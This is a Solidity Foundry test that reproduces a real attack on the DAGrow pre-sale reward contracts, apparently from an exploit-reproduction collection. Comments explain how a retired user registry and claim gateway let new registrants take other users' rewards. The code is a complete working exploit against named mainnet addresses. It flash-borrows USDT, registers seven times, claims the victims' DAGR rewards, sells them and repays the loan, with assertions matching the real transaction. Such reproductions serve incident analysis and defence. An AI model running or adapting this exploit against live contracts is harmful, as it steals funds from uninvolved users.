// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 101,260.79 DAGR of 76 users' pre-sale rewards over 48 transactions (this one: 1,400.95 DAGR,
//                         sold for 1,454.11 USDT)
// Attacker : https://etherscan.io/address/0x7200780678421898143049e9719f0400169e380e
// Attack Contract : https://etherscan.io/address/0x0355af5bd7ec083d35916bcf6154757d74c8dc9e
// Vulnerable Contract : https://etherscan.io/address/0xa50c34ed2c7d373f5f0b55ab0e3ec1d244aa96eb (claim gateway)
// Attack Tx : https://etherscan.io/tx/0x1118e797bad9bc051d4c461e1f7a6a35910f285c34d53fdcc2a29b6492fc31af

// @Info
// Claim gateway : 0xA50C34eD2C7D373f5F0B55aB0e3ec1D244AA96eB (proxy, not verified)
// Pre-sale ledger : 0x41E87F6876Ea36D0b428763FD71EC9d43C71810E (proxy, not verified)
// Reward vault : 0x235f7326d0f1c0d0945af892fA775d099501D7A9 (proxy, not verified)
// Retired user registry : https://etherscan.io/address/0x44b06701971637eb4f748ff543472b91fe8c19b1#code
// Registration of the retired registry : https://etherscan.io/address/0x69b50bcac8ac32016ed437de7c64472f50fcaaf3#code
// Live user registry : 0x9C9D16F619Ef4D5a755c63F49108D701A2147901 (proxy, not verified)

// @Analysis
//
// DAGrow numbers its users 1, 2, 3, ... in a registry, and the pre-sale ledger stores every position and its rewards
// under that number. In May 2026 the project moved to a new registry. It copied the 618 users of the old one, so both
// registries agreed up to id 618, and from then on new users joined only the new registry (864 at the attack block).
//
// Two pieces of the old deployment stayed switched on: anyone could still register in the old registry for 50 USDT,
// and the old claim gateway was still whitelisted in the ledger. claimAllRewards(nftId) of that gateway asks the OLD
// registry who the caller is and then tells the ledger to pay the rewards of that user id to the caller. The ledger
// trusts the gateway and does not compare the caller with the owner of the position. The next id the old registry
// handed out was 619, which in the ledger is somebody else's position.
//
// Attack steps (all in one transaction):
//   1. Flash borrow 350 USDT from Balancer, the price of seven registrations.
//   2. Seven times: regUser() in the old registry, which returns ids 619 to 625, then claimAllRewards() with the NFT
//      just received. The vault sends the rewards of the live user with the same id: 1,400.945998994836220383 DAGR.
//   3. Sell the DAGR in the project's DAGR/USDT pool for 1,454.113374 USDT. The pool keeps a 5% fee in DAGR, which
//      goes back to the vault, so the vault is down 1,330.898699045094409364 DAGR.
//   4. Repay Balancer. 1,104.113374 USDT is left.
// No price is manipulated. The pool is only where the DAGR is sold.
//
// The only fixed inputs are the attacker's own choices: seven registrations, the user names and an existing referral
// code. Everything else is read from chain state, and the result matches the attack transaction to the last unit.

interface IDAGrowToken {
    function balanceOf(
        address account
    ) external view returns (uint256);
    // Declared without a return value so the same interface fits USDT, which returns nothing.
    function transfer(
        address to,
        uint256 amount
    ) external;
    function approve(
        address spender,
        uint256 amount
    ) external;
}

interface IDAGrowRegistry {
    struct UserData {
        uint256 userId;
        address userAddress;
        uint256 nftId;
        uint256 fuel;
        string customName;
    }

    function userCounter() external view returns (uint256);
    function getUserById(
        uint256 userId
    ) external view returns (UserData memory);
}

interface IDAGrowRegistration {
    function registrationFee() external view returns (uint256);
    function regUser(
        string calldata referrer,
        string calldata name
    ) external;
}

interface IDAGrowClaimGateway {
    function claimAllRewards(
        uint256 nftId
    ) external;
}

interface IDAGrowLedger {
    // Returns (positions[], principal, total rewards, claimable rewards, ...). Only the leading words are read here.
    function getUserPortfolio(
        uint256 userId
    ) external view returns (uint256 positionsOffset, uint256 principal, uint256 totalRewards, uint256 claimable);
}

interface IDAGrowPool {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface IDAGrowBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

contract DAGrow_exp is BaseTestWithBalanceLog {
    uint256 blocknumToForkFrom = 26_708_456 - 1;

    IDAGrowToken constant USDT = IDAGrowToken(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IDAGrowToken constant DAGR = IDAGrowToken(0xFD06F2eA2A769A7698e3A5eF4a42A41A2cC0d4B9);
    IDAGrowRegistry constant OLD_REGISTRY = IDAGrowRegistry(0x44B06701971637EB4F748FF543472b91fE8c19B1);
    IDAGrowRegistry constant LIVE_REGISTRY = IDAGrowRegistry(0x9C9D16F619Ef4D5a755c63F49108D701A2147901);
    IDAGrowLedger constant LEDGER = IDAGrowLedger(0x41E87F6876Ea36D0b428763FD71EC9d43C71810E);
    address constant REWARD_VAULT = 0x235f7326d0f1c0d0945af892fA775d099501D7A9;
    address constant POOL = 0x9fC2038b773bDe9E44fDaBA0e5093647f53C5105;

    uint256 constant REGISTRATIONS = 7;

    function setUp() public {
        vm.createSelectFork("mainnet", blocknumToForkFrom);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(DAGR), "DAGR");
        vm.label(address(OLD_REGISTRY), "Retired registry");
        vm.label(address(LIVE_REGISTRY), "Live registry");
        vm.label(address(LEDGER), "Pre-sale ledger");
        vm.label(REWARD_VAULT, "Reward vault");
        vm.label(POOL, "DAGR/USDT pool");
        vm.label(0xA50C34eD2C7D373f5F0B55aB0e3ec1D244AA96eB, "Claim gateway");
        vm.label(0x69B50BcAc8Ac32016ed437dE7C64472f50FCAAF3, "Retired registration");
        vm.label(0xBA12222222228d8Ba445958a75a0704d566BF2C8, "Balancer Vault");
    }

    function testExploit() public balanceLog {
        // The retired registry will hand out these ids next. In the ledger they belong to users of the live registry.
        uint256 firstId = OLD_REGISTRY.userCounter() + 1;
        uint256 rewardsOwed;
        for (uint256 id = firstId; id < firstId + REGISTRATIONS; id++) {
            (,,, uint256 claimable) = LEDGER.getUserPortfolio(id);
            rewardsOwed += claimable;
            emit log_named_uint("User id", id);
            emit log_named_address("  position owner", LIVE_REGISTRY.getUserById(id).userAddress);
            emit log_named_decimal_uint("  DAGR rewards owed", claimable, 18);
        }
        uint256 vaultBefore = DAGR.balanceOf(REWARD_VAULT);
        uint256 poolBefore = USDT.balanceOf(POOL);
        uint256 attackerBefore = USDT.balanceOf(address(this));

        DAGrowAttack attack = new DAGrowAttack();
        vm.label(address(attack), "DAGrowAttack");
        attack.attack(REGISTRATIONS);

        uint256 profit = USDT.balanceOf(address(this)) - attackerBefore;
        uint256 vaultLoss = vaultBefore - DAGR.balanceOf(REWARD_VAULT);
        uint256 poolLoss = poolBefore - USDT.balanceOf(POOL);
        emit log_named_decimal_uint("Rewards taken from the position owners (DAGR)", rewardsOwed, 18);
        emit log_named_decimal_uint("Reward vault loss after the pool's fee (DAGR)", vaultLoss, 18);
        emit log_named_decimal_uint("Pool USDT paid out", poolLoss, 6);
        emit log_named_decimal_uint("Attacker profit (USDT)", profit, 6);

        // The owners have nothing left to claim, although none of them took part.
        for (uint256 id = firstId; id < firstId + REGISTRATIONS; id++) {
            (,,, uint256 claimable) = LEDGER.getUserPortfolio(id);
            assertEq(claimable, 0, "rewards left");
            assertTrue(LIVE_REGISTRY.getUserById(id).userAddress != address(attack), "attacker owns the position");
        }
        // Same figures as the attack transaction.
        assertEq(rewardsOwed, 1_400_945_998_994_836_220_383, "claimed DAGR differs from the attack transaction");
        assertEq(vaultLoss, 1_330_898_699_045_094_409_364, "vault loss differs from the attack transaction");
        assertEq(poolLoss, 1_454_113_374, "pool loss differs from the attack transaction");
        assertEq(profit, 1_104_113_374, "profit differs from the attack transaction");
    }
}

contract DAGrowAttack {
    IDAGrowToken constant USDT = IDAGrowToken(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IDAGrowToken constant DAGR = IDAGrowToken(0xFD06F2eA2A769A7698e3A5eF4a42A41A2cC0d4B9);
    IDAGrowRegistry constant OLD_REGISTRY = IDAGrowRegistry(0x44B06701971637EB4F748FF543472b91fE8c19B1);
    IDAGrowRegistration constant REGISTRATION = IDAGrowRegistration(0x69B50BcAc8Ac32016ed437dE7C64472f50FCAAF3);
    IDAGrowClaimGateway constant GATEWAY = IDAGrowClaimGateway(0xA50C34eD2C7D373f5F0B55aB0e3ec1D244AA96eB);
    IDAGrowPool constant POOL = IDAGrowPool(0x9fC2038b773bDe9E44fDaBA0e5093647f53C5105);
    IDAGrowBalancerVault constant BALANCER = IDAGrowBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

    uint256 registrations;

    function attack(
        uint256 count
    ) external {
        registrations = count;

        // Step 1: borrow the registration fees.
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(USDT);
        amounts[0] = count * REGISTRATION.registrationFee();
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        USDT.transfer(msg.sender, USDT.balanceOf(address(this)));
    }

    // Balancer V2 flash loan callback (no fee).
    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata,
        bytes calldata
    ) external {
        require(msg.sender == address(BALANCER), "only Balancer");
        USDT.approve(address(REGISTRATION), type(uint256).max);

        // Step 2: become the next user of the retired registry and claim the rewards the ledger keeps under that id.
        for (uint256 i; i < registrations; i++) {
            // "dagrow" is the referral code of user 1. Names must be unused.
            REGISTRATION.regUser("dagrow", string(abi.encodePacked("poc", bytes1(uint8(0x30 + i)))));
            uint256 nftId = OLD_REGISTRY.getUserById(OLD_REGISTRY.userCounter()).nftId;
            GATEWAY.claimAllRewards(nftId);
        }

        // Step 3: sell the rewards.
        uint256 dagr = DAGR.balanceOf(address(this));
        DAGR.approve(address(POOL), dagr);
        address[] memory path = new address[](2);
        path[0] = address(DAGR);
        path[1] = address(USDT);
        POOL.swapExactTokensForTokens(dagr, 0, path, address(this), block.timestamp);

        // Step 4: repay.
        USDT.transfer(address(BALANCER), amounts[0]);
    }
}
